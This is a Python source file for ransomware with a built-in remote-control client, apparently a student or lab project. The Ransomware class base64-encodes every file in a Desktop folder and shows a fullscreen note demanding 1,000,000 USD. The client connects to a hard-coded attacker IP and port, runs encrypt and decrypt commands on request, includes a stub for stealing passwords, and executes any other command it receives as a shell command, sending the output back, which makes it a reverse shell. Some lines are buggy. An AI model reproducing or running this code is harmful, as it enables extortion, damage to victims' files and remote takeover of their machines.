import socket
import subprocess
import os
import time
import os
import base64
import tkinter as tk

class Ransomware:
    
    def __init__(self):
        self._isencrypted = False
        self.path = os.path.expanduser("~/Desktop/New")

    @property
    def key(self):
        return "SGS_virus"
    
    def obtain_key(self):
        return input("Please enter a key: ")

    def encrypt_file(self, filename):
        try:
            with open(filename, 'rb') as file:
                content = file.read()
            encrypted_data = base64.b64encode(content)
            with open(filename, 'wb') as file:
                file.write(encrypted_data)
        except Exception as e:
            pass


    def decrypt_file(self, filename):
        try:
            with open(filename, 'rb') as file:
                content = file.read()
            decrypted_data = base64.b64decode(content)
            with open(filename, 'wb') as file:
                file.write(decrypted_data)
        except Exception as e:
            pass

    def get_files_in_folder(self, path):
        collected_files = []

        for root, dirs, files in os.walk(path):
            for file_name in files:
                if file_name == 'README.md' or file_name == "ransomware.py" or file_name == "target.py":
                    continue
                file_path = os.path.join(root, file_name)
                collected_files.append(file_path)
        return collected_files

    def encrypt_files_in_folder(self, path):
        num_encrypted_files = 0
        files = self.get_files_in_folder(path)
        print("file amount= "+ str(len(files)))
        for file in files:
            self.encrypt_file(file)
            num_encrypted_files += 1

        self.show_message()

        return num_encrypted_files

    def decrypt_files_in_folder(self, path):
        # key = self.obtain_key()
        # if key != self.key:
        #     print('Wrong key!')
        #     return

        files = self.get_files_in_folder(path)

        for file in files:
            self.decrypt_file(file)


    def show_message(self):
        root = tk.Tk()
        root.attributes("-fullscreen", True)  # Full-screen window
        root.configure(background='black')

        label = tk.Label(
            root,
            text="Hi, all your files have been encrypted. \nPlease "
            "send 1,000,000 USD on this address to get decryption",
            font=("Arial", 30),
            fg="white",
            bg="black"
        )
        label.pack(expand=True)

        root.bind("<Escape>", lambda e: root.destroy())  # Exit on pressing Esc
        root.mainloop()

    def execute_encryption(self, force = False):
        if not self._isencrypted or force:
            encrypted_count = self.encrypt_files_in_folder(self.path)
            print(f'Number of encrypted files: {encrypted_count}')
            self._isencrypted = True
            return "Files encrypted successfuly"
        else:
            return "Files already encrytpted"
            
    def execute_decryption(self, force = False):
        if self._isencrypted or force:
            self.decrypt_files_in_folder(self.path)
            self._isencrypted = False
            return "Files decrypted successfuly"
        else:
            return "Files are not encrytpted"


# Client acts as the malware on the victim's machine
ATTACKER_IP = "192.168.1.115"
ATTACKER_PORT = 5000
is_connected = False
with socket.socket() as soc:
    while not is_connected:
        try:
        # Connect to the attacker and wait for a command
            soc.connect((ATTACKER_IP, ATTACKER_PORT)) 
        except Exception as e:
            time.sleep(3600)
            continue

        is_connected = True
        rans = Ransomware()
        # result = "no output"
        while True:
            command = soc.recv(256).decode()
            if command.lower() == "q":
                break 
            if command[:7] == "encrypt":
                if command[8:] == "-f":
                    result = rans.execute_encryption(force = True)
                else:
                    result = rans.execute_encryption()
                
            elif command[:7] == "decrypt":
                if command[8:] == "-f":
                    result = rans.execute_decryption(force = True)
                else:
                    result = rans.execute_decryption()
            elif command == "steal passwords":
                #run password_stealing
                pass
            else:
                if command[:2] == "cd" and len(command) > 2:
                    try:
                        os.chdir(command[3:])
                        result = os.getcwd()
                    except FileNotFoundError as e:
                        result = str(e)
                    soc.send(result.encode())
                    continue
                # Execute the command and send back the output
                process = subprocess.run(
                    command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE
                )
                result = process.stdout + process.stderr
                soc.send(result or "No output".encodes())
    
